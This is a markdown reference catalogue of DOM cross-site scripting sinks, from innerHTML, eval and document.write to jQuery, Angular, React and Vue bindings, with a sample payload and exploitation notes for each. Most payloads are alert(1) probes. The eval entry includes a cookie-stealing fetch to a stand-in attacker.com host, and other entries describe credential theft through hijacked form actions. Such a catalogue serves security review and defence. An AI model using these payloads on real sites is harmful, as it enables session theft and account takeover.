# DOM XSS Sink Catalog

Complete reference of dangerous output points (sinks) where attacker-controlled data can achieve JavaScript execution or other security impact. Organized by danger level.

---

## Critical Sinks — Direct Code Execution or HTML Injection

### innerHTML / outerHTML

- **Context**: HTML parsing context. Assigned string is parsed as HTML and rendered into DOM
- **Payload requirements**: Must contain valid HTML that triggers JavaScript execution. Event handler attributes are most reliable: `<img src=x onerror=alert(1)>`, `<svg onload=alert(1)>`, `<details open ontoggle=alert(1)>`. `<script>` tag does NOT execute when inserted via innerHTML (browser security restriction), so event handlers are required
- **Common framework wrappers**: jQuery `.html()`, Angular `[innerHTML]` binding (sanitized by default — bypass required), React `dangerouslySetInnerHTML` (explicit opt-in to unsafe)
- **Exploitation notes**: If value is entity-encoded (`&lt;` instead of `<`), payload will render as text, not HTML. Check whether application or framework encodes before assignment

### outerHTML

- **Context**: Same as innerHTML but replaces entire element including itself
- **Payload requirements**: Same as innerHTML — event handler payloads
- **Exploitation notes**: Replacing element can cause layout disruption that makes attack visible. Use payloads that produce minimal visual change

### document.write() / document.writeln()

- **Context**: Writes raw HTML into document stream during page load. After page finishes loading, calling `document.write()` replaces entire document
- **Payload requirements**: Full HTML injection including `<script>` tags — unlike innerHTML, script tags DO execute when inserted via `document.write()` during page load. Payload: `<script>alert(1)</script>` or event handler tags
- **Exploitation notes**: If called after page load (e.g., in event handler), it replaces entire page, which is destructive but still achieves code execution. Most permissive sink for attackers

### eval()

- **Context**: JavaScript execution context. String argument is parsed and executed as JavaScript code
- **Payload requirements**: Must be valid JavaScript expression or statement. No HTML needed — pure JS: `alert(1)`, `fetch('https://attacker.com/steal?c='+document.cookie)`
- **Common framework wrappers**: `$.globalEval()` (jQuery), various template engines that compile to eval
- **Exploitation notes**: most direct path to code execution. Even partial control of eval argument can be exploitable via string concatenation injection: if `eval('var x = "' + userInput + '"')`, inject `"; alert(1); //`

### setTimeout(string) / setInterval(string)

- **Context**: When called with string first argument (not function), string is eval'd after timeout
- **Payload requirements**: Same as eval — valid JavaScript expression. `setTimeout('alert(1)', 0)` executes immediately
- **Exploitation notes**: Modern linters warn against string arguments, but legacy code and generated code still use them. Function-argument form (`setTimeout(function(){...}, 0)`) is NOT sink

### new Function(string)

- **Context**: Creates new function object from string body, which is then callable
- **Payload requirements**: Valid JavaScript function body. String becomes function body: `new Function('alert(1)')()` or `new Function('return ' + userInput)()`
- **Exploitation notes**: Used by template engines (Handlebars, EJS, lodash templates) to compile template strings into executable functions. If user input reaches template source, it reaches `new Function`

---

## High Sinks — Navigation and URL Injection

### location = / location.href =

- **Context**: Navigates browser to assigned URL
- **Payload requirements**: `javascript:` protocol URL for code execution: `location.href = 'javascript:alert(1)'`. Also useful for phishing with attacker-controlled redirect destinations
- **Exploitation notes**: CSP `script-src` does NOT block `javascript:` URLs assigned to location in all browsers. However, modern Chrome blocks `javascript:` in address bar navigations. Assignment via JavaScript (`location = 'javascript:...'`) still works in most contexts. Some applications validate URL scheme — check for whitelist bypass opportunities

### location.assign() / location.replace()

- **Context**: Same as location assignment — navigates browser. `replace()` does not create history entry
- **Payload requirements**: Same as location assignment — `javascript:` protocol for code execution
- **Exploitation notes**: `location.replace('javascript:alert(1)')` is functionally identical to `location = 'javascript:alert(1)'` but does not add history entry, making back-button behavior different

### window.open()

- **Context**: Opens new window or tab with specified URL
- **Payload requirements**: `javascript:` protocol in URL argument: `window.open('javascript:alert(1)')`. Also exploitable for phishing by opening attacker-controlled URLs
- **Exploitation notes**: Pop-up blockers may prevent `window.open()` unless triggered by user gesture (click). If open is triggered asynchronously after click, some browsers block it. Opened window runs in opener's origin if given `javascript:` URL

---

## Medium Sinks — Attribute and Resource Injection

###.src attribute assignment

- **Context**: Sets source URL for `<img>`, `<script>`, `<iframe>`, `<video>`, `<audio>`, `<source>`, `<embed>`, `<object>` elements
- **Payload requirements**: Depends on element type. For `<script>`: setting `.src` to attacker-controlled URL loads and executes external JavaScript (CSP permitting). For `<iframe>`: `javascript:` protocol or attacker URL. For `<img>`: `javascript:` protocol does not work in modern browsers, but can trigger error handlers if combined with onerror
- **Exploitation notes**: `<script>.src` assignment is highest value — it loads arbitrary JavaScript from external URL. Requires CSP to allow attacker's domain or lack CSP entirely

###.href attribute assignment

- **Context**: Sets destination URL for `<a>`, `<area>`, `<base>`, `<link>` elements
- **Payload requirements**: For `<a>` tags: `javascript:` protocol executes when user clicks link. For `<base>`: changing base URL can redirect all relative resource loads to attacker server. `<link>` with `rel=import` or `rel=stylesheet` can load external resources
- **Exploitation notes**: `<a>` href injection requires user interaction (click). `<base>` href injection is zero-click and affects all relative URLs on page — high impact if achievable

###.action attribute assignment

- **Context**: Sets form submission URL
- **Payload requirements**: Setting form's action to attacker URL steals form submissions (credentials, tokens, user data). `javascript:` protocol also works for code execution on form submit
- **Exploitation notes**: Requires user to submit form. Valuable for credential theft from login forms

###.data attribute assignment

- **Context**: Sets data URL for `<object>` elements
- **Payload requirements**: Can load attacker-controlled content including HTML pages. `<object data="javascript:alert(1)">` works in some browser/context combinations
- **Exploitation notes**: Less commonly exploited but present in legacy applications

### jQuery.html(),.append(),.after(),.before(),.prepend(),.replaceWith()

- **Context**: jQuery methods that parse and insert HTML into DOM, equivalent to innerHTML
- **Payload requirements**: Same as innerHTML — event handler payloads: `$('#target').html('<img src=x onerror=alert(1)>')`
- **Common patterns**: `$(selector).html(userInput)`, `$(selector).append(userInput)`, `$(userInput)` — jQuery constructor itself is sink when passed HTML strings
- **Exploitation notes**: `$(userInput)` where userInput starts with `<` is treated as HTML creation: `$('<img src=x onerror=alert(1)>')` creates and may append element. This is frequently overlooked sink. JQuery 3.x added warnings but still supports this pattern

### $.globalEval()

- **Context**: Executes string as JavaScript in global scope, equivalent to eval
- **Payload requirements**: Same as eval — valid JavaScript expression
- **Exploitation notes**: Used internally by jQuery for script execution. Rarely called directly with user input, but may appear in plugin code

### element.insertAdjacentHTML()

- **Context**: Parses HTML string and inserts it at specified position relative to element
- **Payload requirements**: Same as innerHTML — event handler payloads. Positions: `beforebegin`, `afterbegin`, `beforeend`, `afterend`
- **Exploitation notes**: Less commonly used than innerHTML but functionally equivalent for injection purposes

### Range.createContextualFragment()

- **Context**: Parses HTML string into DocumentFragment using context of range's container
- **Payload requirements**: Same as innerHTML. `<script>` tags MAY execute in some contexts (unlike innerHTML), making this potentially more dangerous
- **Exploitation notes**: Rarely seen in application code but used by some libraries and frameworks internally

### Handlebars {{{triple-stash}}}

- **Context**: Handlebars triple-stash syntax outputs value WITHOUT HTML escaping (double-stash `{{}}` escapes)
- **Payload requirements**: HTML payloads with event handlers, same as innerHTML
- **Exploitation notes**: Developers use triple-stash when they want to render "safe" HTML. If value is user-controlled, it is direct DOM XSS sink. Search for `{{{` in Handlebars templates

### Angular bypassSecurityTrust*

- **Context**: Angular's DomSanitizer marks values as trusted, bypassing Angular's built-in sanitization
- **Payload requirements**: Depends on trust type: `bypassSecurityTrustHtml` allows HTML injection, `bypassSecurityTrustScript` allows script injection, `bypassSecurityTrustUrl` allows javascript: URLs, `bypassSecurityTrustResourceUrl` allows arbitrary resource loading
- **Exploitation notes**: Any call to `bypassSecurityTrust*` with user-controlled input is DOM XSS. Search for these method names in Angular codebases. Developers often call them to "fix" sanitization errors without understanding security implications

### React dangerouslySetInnerHTML

- **Context**: React's explicit opt-in to set innerHTML on component
- **Payload requirements**: HTML payloads with event handlers. Usage: `<div dangerouslySetInnerHTML={{__html: userInput}} />`
- **Exploitation notes**: name is intentionally scary to discourage use. If `__html` value is user-controlled, it is direct DOM XSS. Search for `dangerouslySetInnerHTML` in React codebases

### Vue v-html

- **Context**: Vue directive that sets innerHTML of element
- **Payload requirements**: HTML payloads with event handlers. Usage: `<div v-html="userInput"></div>`
- **Exploitation notes**: Vue documentation warns against using v-html with user input. Search for `v-html` in Vue templates. Note that `{{ }}` interpolation in Vue is safe (text content, not HTML), so only `v-html` is sink
